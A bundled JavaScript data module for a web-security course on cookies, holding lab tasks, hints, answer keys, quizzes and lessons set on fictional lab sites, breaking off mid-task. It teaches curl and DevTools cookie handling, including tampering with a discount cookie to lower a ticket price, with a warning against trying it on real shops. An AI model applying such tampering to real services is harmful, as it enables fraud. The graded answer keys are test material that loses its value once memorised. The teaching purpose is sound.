import"./chunk.JYSITELL.js";var o={id:"15-cookies",number:15,title:"Cookies, sessions and tokens",tagline:"How a website knows that it is still you, and how somebody else can become you.",skills:["Cookies","Cookie attributes","Tracking","Server sessions","Session fixation and theft","CSRF","Web storage","JSON Web Tokens","Refresh tokens","Same-origin policy","CORS","DevTools","Intercepting proxy"],summary:"HTTP forgets you after every answer. Cookies, sessions and tokens help it to remember. You watch each of them travel, take them apart, see what goes wrong when one attribute is missing, and repair the settings of real services.",qc:[19,18,18,14,9,9,5],labs:[{schema_version:1,id:"01-the-web-forgets",title:"The web forgets you",summary:"The ferry greets you by name, and one click later it does not know you any more. Find out why HTTP forgets, how a cookie helps, and why a price should never stand in one.",track:"core",difficulty:"beginner",estimated_minutes:40,tags:["http","cookies","set-cookie","curl","devtools"],objectives:["Say why HTTP is stateless","Follow a cookie from the server to the browser and back","Keep, read, change and delete cookies with curl and DevTools","Say what a server may believe and what not"],standards:{rfc:["RFC 9110","RFC 6265"],cwe:["CWE-565","CWE-472"],owasp:["A06:2025"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["web","cookies"],apps:["tide","terminal","lens","files","guide"],open:["tide","terminal"],banner:!1,notify:{title:"From Lily: is our ferry page broken?",body:"I told ferry.harbourline.lab my name. It said hello. One click later it called me a stranger! And yesterday somebody bought a ticket for almost nothing. Can you look at how this page remembers things, and how it does not?",icon:"tide"},web:{sites:["ferry"],start:"https://ferry.harbourline.lab/hello"}},checks:[{id:"hello",title:"Tell the ferry your name: send the form `name=Lily` to `https://ferry.harbourline.lab/hello`, with curl",type:"simulated_state",condition:"handLike(/^POST \\/hello [\\s\\S]*\\n\\n[^\\n]*name=\\w[\\s\\S]*=>\\nHTTP\\/\\S+ 200/)",see:{t:"HTTP has no memory",id:"s-http-has-no-memory"},near:[{k:"cmd",re:"curl .*-b",fl:"",html:"<code>-b</code> sends a cookie. The name goes into the body, with <code>-d</code>."},{k:"cmd",re:"\\?name=",fl:"",html:"This puts the name into the address. The form uses POST, so use <code>-d &#39;name=Lily&#39;</code>."},{k:"prog",name:"curl"}],hints:["A form is sent with <code>-d</code>.","<code>-d &#39;name=Lily&#39;</code>, then the address with <code>/hello</code> at the end.","<code>curl -d &#39;name=Lily&#39; https://ferry.harbourline.lab/hello</code>"],learnHtml:"Begin with the complaint. Lily typed her name into a form, and the page was friendly. You send the same form with curl, so that you see exactly one request and one answer.",answer:{cmds:["curl -d 'name=Lily' https://ferry.harbourline.lab/hello"]},titleHtml:"Tell the ferry your name: send the form <code>name=Lily</code> to <code>https://ferry.harbourline.lab/hello</code>, with curl"},{id:"who",title:"Now ask for `/who`, on the same server. What does the page call you?",type:"answer_submitted",prompt:"One word",accept:["stranger","hello stranger","a stranger"],see:{t:"HTTP has no memory",id:"s-http-has-no-memory"},near:[{k:"ans",v:"lily",html:"You wish! Read the heading of <code>/who</code>."},{k:"ans",v:"nobody",html:"Close. Look at the text between <code>&lt;h1&gt;</code> and <code>&lt;/h1&gt;</code>."}],hints:["Ask for <code>https://ferry.harbourline.lab/who</code>.","Read the large heading of the page.","It says: Hello <strong>stranger</strong>."],learnHtml:"The page met you two seconds ago. But this is a new request, and nothing in it says who you are. The server has no way to know. It did not forget you, it never knew that it is you.",answer:{v:"stranger"},titleHtml:"Now ask for <code>/who</code>, on the same server. What does the page call you?"},{id:"header",title:"Ask for the start page `/` with its headers. Which header asks the browser to remember something?",type:"answer_submitted",prompt:"Name of the header",accept:["Set-Cookie","set-cookie:"],see:{t:"What a cookie is",id:"s-what-a-cookie-is"},near:[{k:"ans",v:"cookie",html:"This is the header of the way back, from the browser to the server. Here the server speaks."},{k:"ans",v:"cache-control",html:"This one is about copies in the cache. Look for the line with <code>visits</code>."}],hints:["<code>curl -i</code> shows the headers above the page.","<code>curl -i https://ferry.harbourline.lab/</code>. Look for a line with <code>visits=1</code>.","The header is <strong>Set-Cookie</strong>."],learnHtml:"The start page is cleverer. It counts your visits. So it needs a note that lies on your side. Look at the headers of the answer: one of them carries a value that is meant to come back.",answer:{v:"Set-Cookie"},titleHtml:"Ask for the start page <code>/</code> with its headers. Which header asks the browser to remember something?"},{id:"two",title:"How many cookies does this one answer bring?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"What a cookie is",id:"s-what-a-cookie-is"},near:[{k:"ans",v:"1",html:"Look again. There is a second line of the same name."}],hints:["Count the lines that begin with <code>set-cookie</code>.","<code>curl -si https://ferry.harbourline.lab/ | grep -ic &#39;^set-cookie:&#39;</code>","There are <strong>2</strong>: <code>visits</code> and <code>lang</code>."],learnHtml:"Many headers can hold several values in one line. This one cannot. Each cookie has its own line, because the date of a cookie may contain a comma.",answer:{v:"2"},titleHtml:"How many cookies does this one answer bring?"},{id:"byhand",title:"Be the browser: ask for `/` once more, and send the cookie `visits=7` along",type:"simulated_state",condition:"handLike(/^GET \\/ [\\s\\S]*\\ncookie: ?[^\\n]*visits=7\\b[\\s\\S]*=>\\n[\\s\\S]*set-cookie: ?visits=8/i)",see:{t:"Cookies with curl",id:"s-cookies-with-curl"},near:[{k:"cmd",re:"-c",fl:"",html:"<code>-c</code> stores cookies. To send one, use <code>-b</code>."},{k:"cmd",re:"-H",fl:"",html:"This works, too, if the header is complete: <code>-H &#39;Cookie: visits=7&#39;</code>."},{k:"prog",name:"curl"}],hints:["The option <code>-b</code> sends a cookie.","<code>-b &#39;visits=7&#39;</code> in front of the address. With <code>-i</code> you also see the new value.","<code>curl -i -b &#39;visits=7&#39; https://ferry.harbourline.lab/</code>"],learnHtml:"Now you play the browser. You have never been here seven times, but the server only sees the note that you show. Look at the number on the page, and at the new cookie in the answer.",answer:{cmds:["curl -i -b 'visits=7' https://ferry.harbourline.lab/"]},titleHtml:"Be the browser: ask for <code>/</code> once more, and send the cookie <code>visits=7</code> along"},{id:"jar",title:"Let curl do this work: keep the cookies in the file `jar.txt` and send them back, until the page says that this is your visit number **3**",type:"simulated_state",condition:"handLike(/^GET \\/ [\\s\\S]*\\ncookie: ?[^\\n]*visits=2\\b[\\s\\S]*=>\\n[\\s\\S]*set-cookie: ?visits=3\\b/i) && exists(/home/learner/jar.txt)",see:{t:"Cookies with curl",id:"s-cookies-with-curl"},near:[{k:"if",cond:"exists(/home/learner/jar.txt)",html:"The jar is there. Send it with <code>-b jar.txt</code>, and store the answer with <code>-c jar.txt</code>, both in one command. Then repeat it."},{k:"prog",name:"curl"}],hints:["You need <code>-b</code> to read the file and <code>-c</code> to write it, with the same name.","<code>curl -b jar.txt -c jar.txt https://ferry.harbourline.lab/</code>. Press the arrow key up to repeat it.","Three times. The first time, <code>jar.txt</code> does not exist yet. curl starts with an empty jar, and then writes the file."],learnHtml:"Nobody wants to do this by hand. curl has a cookie jar, a simple text file. With both options in one command, it behaves like a browser. Run the command three times and watch the number grow.",answer:{cmds:["curl -s -b jar.txt -c jar.txt https://ferry.harbourline.lab/ | grep visit","curl -s -b jar.txt -c jar.txt https://ferry.harbourline.lab/ | grep visit","curl -s -b jar.txt -c jar.txt https://ferry.harbourline.lab/ | grep visit","cat jar.txt"]},titleHtml:"Let curl do this work: keep the cookies in the file <code>jar.txt</code> and send them back, until the page says that this is your visit number <strong>3</strong>"},{id:"days",title:"The cookie `lang` lives longer than the other one. After how many **days** does it end?",detail:"`Max-Age` counts in seconds",type:"answer_submitted",prompt:"Days",accept:["30","30 days","thirty"],see:{t:"What a cookie is",id:"s-what-a-cookie-is"},near:[{k:"ans",v:"2592000",html:"These are the seconds. Divide by 86400."},{k:"ans",v:"720",html:"These are the hours. A day has 24 of them."}],hints:["Look at the line <code>set-cookie: lang=...</code> once more.","<code>Max-Age=2592000</code>. A day has 86400 seconds. <code>echo $((2592000 / 86400))</code>","2592000 divided by 86400 is <strong>30</strong>."],learnHtml:"The cookie <code>visits</code> has no end date. <code>lang</code> has one, because nobody wants to choose the language every morning. The number behind <code>Max-Age</code> is in seconds.",answer:{v:"30"},titleHtml:"The cookie <code>lang</code> lives longer than the other one. After how many <strong>days</strong> does it end?",detailHtml:"<code>Max-Age</code> counts in seconds"},{id:"browser",title:"Open `https://ferry.harbourline.lab/` in Tidebrowser, and reload it until your visit number is 3 or more there, too",type:"simulated_state",condition:"cook(visits, value >= 3)",see:{t:"Cookies in the DevTools",id:"s-cookies-in-the-devtools"},near:[{k:"if",cond:"jar(visits)",html:"Good, the browser has the cookie. Reload until the page says number 3 or more."},{k:"if",cond:"app(terminal)",html:"curl and Tidebrowser do not share their cookies. Use the window of Tidebrowser here."}],hints:["Type <code>https://ferry.harbourline.lab/</code> into the address bar.","Press the round arrow next to the address bar, two times.","The page must say: This is your visit number 3."],learnHtml:"Now the real thing. A browser stores each cookie and sends it back, without a word to you. It has its own jar. It knows nothing about the file of curl, so it begins at 1.",answer:{steps:["The page must say: This is your visit number 3."]},titleHtml:"Open <code>https://ferry.harbourline.lab/</code> in Tidebrowser, and reload it until your visit number is 3 or more there, too"},{id:"change",title:"Open the DevTools, `Storage`, `Cookies`. Change the value of `visits` to **99**, and reload the page",type:"simulated_state",condition:"dev.cookie == visits && cook(visits, value >= 100)",see:{t:"Cookies in the DevTools",id:"s-cookies-in-the-devtools"},near:[{k:"if",cond:"dev.cookie == visits",html:"The value is changed. Now reload the page, so that the browser sends it."},{k:"if",cond:"dev.panel == store",html:"Click the number in the column <code>Value</code>, in the line <code>visits</code>."}],hints:["Press <code>DevTools</code> at the top right, then <code>Storage</code>.","In the list <code>Cookies</code>, click the value of <code>visits</code> and type <code>99</code>.","Then reload the page. It says: This is your visit number 100."],learnHtml:"The note lies in your browser, and you are its owner. You may write on it. In the DevTools you do not need any trick for that: click the value, type another one, and the next request carries it.",answer:{steps:["Then reload the page.","It says: This is your visit number 100."]},titleHtml:"Open the DevTools, <code>Storage</code>, <code>Cookies</code>. Change the value of <code>visits</code> to <strong>99</strong>, and reload the page"},{id:"price",title:"Open `/ticket`. The discount stands in a cookie, too. What does the ticket cost, if you change `discount` to **50**?",type:"answer_submitted",prompt:"Price",accept:["£10.00","£10","10","10.00","10 pounds"],see:{t:"The visitor owns the cookie",id:"s-the-visitor-owns-the-cookie"},near:[{k:"ans",v:"£20.00",html:"This is the normal price. Did you reload after the change?"},{k:"ans",v:"£0.00",html:"That was a discount of 100. Try 50."}],hints:["Open <code>https://ferry.harbourline.lab/ticket</code>. A new cookie appears in the list.","Change <code>discount</code> to <code>50</code>, and reload the page. Or use curl: <code>curl -b &#39;discount=50&#39; https://ferry.harbourline.lab/ticket</code>","Half of £20.00 is <strong>£10.00</strong>."],learnHtml:"For visits, it is only funny. For money, it is not. Somebody put the discount into a cookie, because it was easy. This is how the cheap ticket was sold. This is a test page of our own company. Never try it in a real shop.",answer:{v:"£10.00"},titleHtml:"Open <code>/ticket</code>. The discount stands in a cookie, too. What does the ticket cost, if you change <code>discount</code> to <strong>50</strong>?"},{id:"seal",title:"Open `/points`. This cookie has a **seal**. Give yourself more points, reload, and see what the server does",type:"simulated_state",condition:"rawLike(/^GET \\/points [\\s\\S]*\\ncookie: ?[^\\n]*points=[\\s\\S]*=>\\n[\\s\\S]*\\nset-cookie: ?points=/i)",see:{t:"The visitor owns the cookie",id:"s-the-visitor-owns-the-cookie"},near:[{k:"if",cond:"dev.cookie == points",html:"Changed. Now reload <code>/points</code>, so that the server can look at it."},{k:"if",cond:"tide.url ~ /\\/points/",html:"The cookie is in the DevTools, under <code>Storage</code>. Change its value there."}],hints:["Open <code>https://ferry.harbourline.lab/points</code>, and find the cookie <code>points</code> in the DevTools.","Change the 40 in front of the dot into 4000. Leave the rest as it is. Reload.","The page says: This cookie was changed. With curl: <code>curl -b &#39;points=4000.abc&#39; https://ferry.harbourline.lab/points</code>"],learnHtml:"If a value must live in a cookie, the server can seal it. Behind the dot stands a signature. It is made from the value and a key that only the server knows. Try to beat it.",answer:{steps:["The page says: This cookie was changed.","With curl: <code>curl -b &#39;points=4000.abc&#39; https://ferry.harbourline.lab/points</code>"]},titleHtml:"Open <code>/points</code>. This cookie has a <strong>seal</strong>. Give yourself more points, reload, and see what the server does"},{id:"reopen",title:"Choose `Close and reopen the browser` in the menu of Tidebrowser. Look at the cookies again. Which cookie of the ferry is still there?",detail:"Open the ferry again to use the DevTools. A cookie that is new shows its first value",type:"answer_submitted",prompt:"Name",accept:["lang"],see:{t:"Cookies in the DevTools",id:"s-cookies-in-the-devtools"},near:[{k:"ans",v:"visits",html:"If you opened the start page, it is a new one: it counts from 1 again. Look on the page <code>/who</code>."},{k:"ans",v:"discount",html:"This one had no <code>Max-Age</code>. It ended with the browser."}],hints:["The menu is the button with three dots, at the top right of Tidebrowser.","After <code>Close and reopen the browser</code>, open <code>https://ferry.harbourline.lab/who</code>. This page sets no cookies. Look into <code>Storage</code> there.","Only <strong>lang</strong> has an end date, so only this one is left."],learnHtml:"Two kinds of cookies: those with an end date, and those without. The second kind lives only until the browser is closed. Do it, and look who survived.",answer:{v:"lang"},titleHtml:"Choose <code>Close and reopen the browser</code> in the menu of Tidebrowser. Look at the cookies again. Which cookie of the ferry is still there?",detailHtml:"Open the ferry again to use the DevTools. A cookie that is new shows its first value"}],flags:[],quiz:[{id:"q1",prompt:"HTTP is called **stateless**. What does it mean?",options:["A server does not say in which country it stands","Each request stands alone, without a past","A server cannot store any data about its visitors","The connection is closed after each picture"],correct:1,explanation:"A server may store as much as it likes. But the protocol does not tell it that two requests came from the same person.",promptHtml:"HTTP is called <strong>stateless</strong>. What does it mean?",optionsHtml:["A server does not say in which country it stands","Each request stands alone, without a past","A server cannot store any data about its visitors","The connection is closed after each picture"],explHtml:"A server may store as much as it likes. But the protocol does not tell it that two requests came from the same person."},{id:"q2",prompt:"Who decides if a cookie goes back to the server?",options:["The network, because it knows the address","The browser, by the rules of the cookie","The person, with a click each time","The server, by asking for it when it needs the value"],correct:1,explanation:"The server only asks. The browser stores the cookie and adds it to each fitting request, without asking you.",promptHtml:"Who decides if a cookie goes back to the server?",optionsHtml:["The network, because it knows the address","The browser, by the rules of the cookie","The person, with a click each time","The server, by asking for it when it needs the value"],explHtml:"The server only asks. The browser stores the cookie and adds it to each fitting request, without asking you."},{id:"q3",prompt:"A shop writes `price=20` into a cookie and reads it again when you pay. What is wrong?",options:["The cookie is too small for a price","Prices need the header `Authorization`","The visitor can write any price","Cookies cannot hold numbers"],correct:2,explanation:"The cookie lies on the computer of the visitor. A price belongs on the server. In the cookie there should be only a number that nobody can guess, or a sealed value.",promptHtml:"A shop writes <code>price=20</code> into a cookie and reads it again when you pay. What is wrong?",optionsHtml:["The cookie is too small for a price","Prices need the header <code>Authorization</code>","The visitor can write any price","Cookies cannot hold numbers"],explHtml:"The cookie lies on the computer of the visitor. A price belongs on the server. In the cookie there should be only a number that nobody can guess, or a sealed value."},{id:"q4",prompt:"What does a seal (signature) on a cookie do?",options:["It stops others from copying the cookie","It hides the value, so that the visitor cannot read it","It shows the server that the value was changed","It makes the cookie live longer"],correct:2,explanation:"Everybody can still read a sealed cookie and copy it. But without the secret key of the server, nobody can make a fitting seal for another value.",promptHtml:"What does a seal (signature) on a cookie do?",optionsHtml:["It stops others from copying the cookie","It hides the value, so that the visitor cannot read it","It shows the server that the value was changed","It makes the cookie live longer"],explHtml:"Everybody can still read a sealed cookie and copy it. But without the secret key of the server, nobody can make a fitting seal for another value."},{id:"q5",prompt:"A cookie came without `Max-Age` and without `Expires`. When does it end?",options:["When the browser is closed","After one request","Never","After one day"],correct:0,explanation:"It is called a session cookie. Careful: a browser that opens your old tabs again after the start usually brings these cookies back as well.",promptHtml:"A cookie came without <code>Max-Age</code> and without <code>Expires</code>. When does it end?",optionsHtml:["When the browser is closed","After one request","Never","After one day"],explHtml:"It is called a session cookie. Careful: a browser that opens your old tabs again after the start usually brings these cookies back as well."}],groups:[{title:"HTTP has no memory",checks:["hello","who"]},{title:"A note that comes back",checks:["header","two","byhand","jar","days"]},{title:"The browser does it for you",checks:["browser","change"]},{title:"What a server may believe",checks:["price","seal","reopen"]}],walk:`<ol>
<li><code>curl -d &#39;name=Lily&#39; https://ferry.harbourline.lab/hello</code></li>
<li><code>curl https://ferry.harbourline.lab/who</code></li>
<li><code>curl -i https://ferry.harbourline.lab/</code></li>
<li>Count the lines with <code>set-cookie</code>.</li>
<li><code>curl -b &#39;visits=7&#39; https://ferry.harbourline.lab/</code></li>
<li><code>curl -b jar.txt -c jar.txt https://ferry.harbourline.lab/</code>, three times.</li>
<li>Divide the number behind <code>Max-Age</code> by 86400, the seconds of a day.</li>
<li>Open the ferry in Tidebrowser and reload.</li>
<li><code>DevTools</code>, <code>Storage</code>, <code>Cookies</code>. Click the value of <code>visits</code>. Then reload.</li>
<li>Open <code>/ticket</code>, change <code>discount</code> to 50, reload.</li>
<li>Open <code>/points</code>, change the value of <code>points</code>, reload.</li>
<li>Menu of Tidebrowser, <code>Close and reopen the browser</code>. Then look at the cookies again.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Why HTTP does not know that two requests come from the same person</li>
<li>What a cookie is, and which two headers carry it</li>
<li>How to keep, read, change and delete cookies with curl and in the DevTools</li>
<li>What a server may believe, and what it may not</li>
</ul>
<h2 id="s-http-has-no-memory">HTTP has no memory</h2>
<p>In the module &quot;HTTP in depth&quot; you saw that one request gets one answer. Then it is over. The next request starts from zero. This is called <strong>stateless</strong>: the protocol carries no memory from one request to the next.</p>
<p>This is good for servers. Any server of a big site can answer any request. But it is strange for people: you tell a page your name, and one click later it asks who you are.</p>
<p>You could think of the IP address as a memory. It does not work. A whole office uses one address, and a phone changes its address on the way home.</p>
<h2 id="s-what-a-cookie-is">What a cookie is</h2>
<p>A <strong>cookie</strong> is a small note. The server writes it, the browser keeps it, and the browser shows it again at every visit.</p>
<ol>
<li>The server answers and adds a header: <code>Set-Cookie: visits=1</code></li>
<li>The browser stores the name <code>visits</code> and the value <code>1</code>, together with the name of the server.</li>
<li>The next request to this server carries <code>Cookie: visits=1</code>.</li>
<li>The server reads it, and can answer with <code>Set-Cookie: visits=2</code>.</li>
</ol>
<pre><code>HTTP/2 200
set-cookie: visits=1; Path=/
set-cookie: lang=en; Path=/; Max-Age=2592000

GET / HTTP/2
cookie: visits=1; lang=en
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Header</th>
<th>Direction</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>Set-Cookie</code></td>
<td>Server to browser</td>
<td><strong>One</strong> cookie per line, with rules behind it</td>
</tr>
<tr>
<td><code>Cookie</code></td>
<td>Browser to server</td>
<td>All fitting cookies in one line, only names and values</td>
</tr>
</tbody></table></div>
<p>Look at the difference. The rules (<code>Path</code>, <code>Max-Age</code> and others) go only to the browser. The server never gets them back. The next two labs are about these rules.</p>
<p>The cookie is not a program. It cannot read your files, and it does nothing by itself. It is a text of at most 4096 bytes. The browser sends it only to the site that it came from. Another site never sees it.</p>
<h2 id="s-what-cookies-are-good-for">What cookies are good for</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Use</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>Settings</td>
<td>Language, dark colours</td>
</tr>
<tr>
<td>A shopping cart</td>
<td>The number of the cart</td>
</tr>
<tr>
<td>Being signed in</td>
<td>The number of your <strong>session</strong>. This is the most important one, see the lab &quot;Sessions on the server&quot;</td>
</tr>
<tr>
<td>Counting and advertising</td>
<td>A number for your browser, see the lab &quot;Third-party cookies&quot;</td>
</tr>
</tbody></table></div>
<h2 id="s-cookies-with-curl">Cookies with curl</h2>
<p>curl forgets everything after each command, unless you tell it to remember.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>curl -i URL</code></td>
<td>Shows the headers, and with them every <code>Set-Cookie</code></td>
</tr>
<tr>
<td><code>curl -b &#39;visits=7&#39; URL</code></td>
<td>Sends this cookie</td>
</tr>
<tr>
<td><code>curl -c jar.txt URL</code></td>
<td>Writes the cookies that arrive into a file, the <strong>cookie jar</strong></td>
</tr>
<tr>
<td><code>curl -b jar.txt URL</code></td>
<td>Sends the cookies from this file</td>
</tr>
<tr>
<td><code>curl -b jar.txt -c jar.txt URL</code></td>
<td>Both: read, send, and store the new ones</td>
</tr>
</tbody></table></div>
<p>The option <code>-b</code> takes a text with a <code>=</code> as a cookie. A text without <code>=</code> is the name of a file. The file has one line per cookie:</p>
<pre><code>bakery.example  FALSE  /  TRUE  1797585246  lang  en
</code></pre>
<p>These are the host, &quot;also for hosts below it&quot;, the path, &quot;only over https&quot;, the end as a Unix time (0: a session cookie), the name and the value.</p>
<h2 id="s-cookies-in-the-devtools">Cookies in the DevTools</h2>
<p>In Tidebrowser, open the <code>DevTools</code> and choose <code>Storage</code>, then <code>Cookies</code>. In Chrome and Edge the panel is called <code>Application</code>, in Firefox and Safari <code>Storage</code>. You see a table with every cookie and its rules. Click a value to change it. The small cross at the end of the line deletes the cookie.</p>
<p>In the panel <code>Network</code>, each request has a tab <code>Cookies</code>. It shows what was sent, what came, and what was held back.</p>
<p>The menu of Tidebrowser has <code>Close and reopen the browser</code>. Cookies without a date are gone afterwards. This is the original idea. A real browser that opens your last tabs again usually keeps them, too.</p>
<h2 id="s-the-visitor-owns-the-cookie">The visitor owns the cookie</h2>
<p>The note lies on the computer of the visitor. So the visitor can read it, change it, copy it and delete it. No warning reaches the server.</p>
<blockquote>
<p>A server may never believe a value only because it comes from a cookie.</p>
</blockquote>
<div class="md-t"><table>
<thead>
<tr>
<th>Bad</th>
<th>Better</th>
</tr>
</thead>
<tbody><tr>
<td><code>discount=50</code></td>
<td>The discount stands in the database of the server</td>
</tr>
<tr>
<td><code>role=customer</code></td>
<td>The server looks up the role</td>
</tr>
<tr>
<td><code>user=lily</code></td>
<td>A long random number that only the server can translate</td>
</tr>
</tbody></table></div>
<p>If the value must be in the cookie, the server can add a <strong>seal</strong> (a signature). It is calculated from the value and a secret key. <code>points=40.Zx8c...</code>: change the 40, and the seal does not fit any more. Everybody can still read the value. A seal is no envelope.</p>
<p>This mistake has a number in the list of weaknesses: CWE-565, reliance on cookies without validation.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies" target="_blank" rel="noopener noreferrer">Using HTTP cookies, MDN</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc6265.html" target="_blank" rel="noopener noreferrer">RFC 6265, HTTP State Management Mechanism</a>, and its successor, the draft <a href="https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/" target="_blank" rel="noopener noreferrer">6265bis</a></li>
<li><a href="https://curl.se/docs/http-cookies.html" target="_blank" rel="noopener noreferrer">curl and cookies</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"02-set-cookie",title:"Set-Cookie: where and how long",summary:"In the cookie bakery you write the Set-Cookie line yourself, and the browser is the judge. How long does it live, which pages get it, which hosts get it, and how do you get rid of it again?",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["cookies","set-cookie","domain","path","expires","max-age","devtools"],objectives:["Set the end of a cookie with Max-Age and Expires","Choose the pages and the hosts that get a cookie","Read in the DevTools why a cookie was refused","Delete a cookie from the server"],standards:{rfc:["RFC 6265","draft-ietf-httpbis-rfc6265bis"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["web","cookies"],apps:["tide","terminal","files","guide"],open:["tide"],banner:!1,notify:{title:"From Martin: my cookie does not arrive",body:"I wrote a cookie for bakery.harbourline.lab. The shop window at window.bakery.harbourline.lab does not get it, and the one for the oven turns up everywhere. The bakery has a test page: it sends any Set-Cookie line that you write. Please find out how these rules work, before I break more.",icon:"tide"},web:{sites:["bakery"],start:"https://bakery.harbourline.lab/"}},checks:[{id:"first",title:"Bake your first cookie: name `colour`, value `blue`, for all pages",detail:"`colour=blue; Path=/`",type:"simulated_state",condition:"cook(colour, value == blue)",see:{t:"One line, many rules",id:"s-one-line-many-rules"},near:[{k:"if",cond:"cook(colour)",html:"The name is right. The value must be <code>blue</code>."},{k:"if",cond:"sentLike(/POST https:\\/\\/bakery\\S+ 200/)",html:"The line was sent. Compare it with <code>colour=blue; Path=/</code>: a <code>=</code> between name and value, a semicolon behind it."}],hints:["Open <code>https://bakery.harbourline.lab/</code>. There is one field.","Type only what stands behind <code>Set-Cookie:</code>.","<code>colour=blue; Path=/</code>, then press <code>Bake it</code>."],learnHtml:"The bakery sends exactly the line that you write. Nobody corrects it. The browser reads it, and decides alone what to do with it. This is how you learn the rules without guessing.",answer:{steps:["<code>colour=blue; Path=/</code>, then press <code>Bake it</code>."]},titleHtml:"Bake your first cookie: name <code>colour</code>, value <code>blue</code>, for all pages",detailHtml:"<code>colour=blue; Path=/</code>"},{id:"session",title:"Find it in the DevTools, `Storage`. What stands in the column `Expires / Max-Age`?",type:"answer_submitted",prompt:"One word",accept:["Session"],see:{t:"How long does it live?",id:"s-how-long-does-it-live"},near:[{k:"ans",v:"never",html:"So the browser did not write a date. Which word stands in the column?"},{k:"ans",v:"blue",html:"This is the value. Look three columns further to the right."}],hints:["<code>DevTools</code>, <code>Storage</code>, <code>Cookies</code>.","Look at the line <code>colour</code>, in the column <code>Expires / Max-Age</code>.","It says <strong>Session</strong>."],learnHtml:"You gave no end. So the browser decides, and the DevTools have one word for this kind of cookie.",answer:{v:"Session"},titleHtml:"Find it in the DevTools, <code>Storage</code>. What stands in the column <code>Expires / Max-Age</code>?"},{id:"gone",title:"Close and reopen the browser with the menu of Tidebrowser. The cookie `colour` must be gone",type:"simulated_state",condition:"tide.restarts && !cook(colour)",after:"first",see:{t:"How long does it live?",id:"s-how-long-does-it-live"},near:[{k:"if",cond:"cook(colour)",html:"It is still there. Use the menu entry <code>Close and reopen the browser</code>. Closing one tab is not enough."}],hints:["Tidebrowser has a menu at the top right, with three dots.","<code>Close and reopen the browser</code>. All tabs are closed.","Afterwards open the bakery again, and look into <code>Storage</code>. The cookie is not there."],learnHtml:"Session means here: until the browser is closed. In real life, many people never close their browser, and many browsers bring everything back after a restart. So never build a security rule on this.",answer:{steps:["Afterwards open the bakery again, and look into <code>Storage</code>.","The cookie is not there."]},titleHtml:"Close and reopen the browser with the menu of Tidebrowser. The cookie <code>colour</code> must be gone"},{id:"maxage",title:"Bake `theme=dark`. It lives exactly **one hour**",type:"simulated_state",condition:"cook(theme, life == 3600)",see:{t:"How long does it live?",id:"s-how-long-does-it-live"},near:[{k:"if",cond:"cook(theme, life == session)",html:"It arrived, but without an end. Is <code>Max-Age</code> spelled with a hyphen, and is there a semicolon in front of it?"},{k:"if",cond:"cook(theme)",html:"It lives, but not for 3600 seconds. Bake it again: the new one replaces the old one."}],hints:["One hour has 3600 seconds.","<code>theme=dark; Path=/; Max-Age=3600</code>","Type this line into the field, and press <code>Bake it</code>."],learnHtml:"A cookie for a dark page may live longer than one evening. <code>Max-Age</code> counts in seconds, and begins at the moment when the cookie arrives.",answer:{steps:["Type this line into the field, and press <code>Bake it</code>."]},titleHtml:"Bake <code>theme=dark</code>. It lives exactly <strong>one hour</strong>"},{id:"clock",title:"Move the clock of the lab until the browser throws `theme` away",detail:"The buttons stand above the list of cookies",type:"simulated_state",condition:"clock.skip >= 3600 && !cook(theme) || labclock >= 3600 && !cook(theme)",after:"maxage",see:{t:"How long does it live?",id:"s-how-long-does-it-live"},near:[{k:"if",cond:"cook(theme)",html:"It is still alive. Give the clock another push."}],hints:["<code>DevTools</code>, <code>Storage</code>, <code>Cookies</code>. Above the list stands <code>Lab clock</code>.","Press <code>+1 hour</code>.","If it is still there, press <code>+1 min</code> once more."],learnHtml:"In a real browser you would wait one hour now. Here you can move the clock. Watch the list: the line disappears by itself. The server is not asked, and it is not told either.",answer:{steps:["If it is still there, press <code>+1 min</code> once more."]},titleHtml:"Move the clock of the lab until the browser throws <code>theme</code> away",detailHtml:"The buttons stand above the list of cookies"},{id:"both",title:"Bake `race=1; Max-Age=60; Expires=Wed, 01 Jan 2031 00:00:00 GMT`. Which of the two does the browser obey?",type:"answer_submitted",prompt:"Name of the attribute",accept:["Max-Age","maxage","max age"],see:{t:"How long does it live?",id:"s-how-long-does-it-live"},near:[{k:"ans",v:"expires",html:"Then it would live until 2031. Read the date in the list once more."}],hints:["Copy the whole line from the task into the field.","Look into <code>Storage</code>, line <code>race</code>. Is the end in one minute, or in 2031?","In one minute. So <strong>Max-Age</strong> wins."],learnHtml:"Old servers wrote only <code>Expires</code>, new ones like <code>Max-Age</code>. Some write both, for safety. If they say different things, there must be a rule. Let the browser show you.",answer:{v:"Max-Age"},titleHtml:"Bake <code>race=1; Max-Age=60; Expires=Wed, 01 Jan 2031 00:00:00 GMT</code>. Which of the two does the browser obey?"},{id:"limit",title:"Bake `forever=1` with a `Max-Age` of ten years, 315360000 seconds. How many **days** does the browser really allow?",type:"answer_submitted",prompt:"Days",accept:["400","400 days","399","401"],see:{t:"How long does it live?",id:"s-how-long-does-it-live"},near:[{k:"ans",v:"3650",html:"This is what you asked for. Look at the date that the browser wrote into the list."},{k:"ans",v:"365",html:"Near, but it is a little more than a year. Count again, or look into the lesson."}],hints:["<code>forever=1; Path=/; Max-Age=315360000</code>","Compare the date in the list with today. <code>date</code> in the terminal tells you the day of the lab. The lesson knows the number, too.","The browser allows <strong>400</strong> days."],learnHtml:"Some sites wished that you never forget them. The browsers had enough of that, and cut every lifetime. Look at the date that you really get, and count the days from today.",answer:{v:"400"},titleHtml:"Bake <code>forever=1</code> with a <code>Max-Age</code> of ten years, 315360000 seconds. How many <strong>days</strong> does the browser really allow?"},{id:"path",title:"Bake `oven=hot`, only for the pages under `/oven`. Prove it: open `/oven/show`, and open 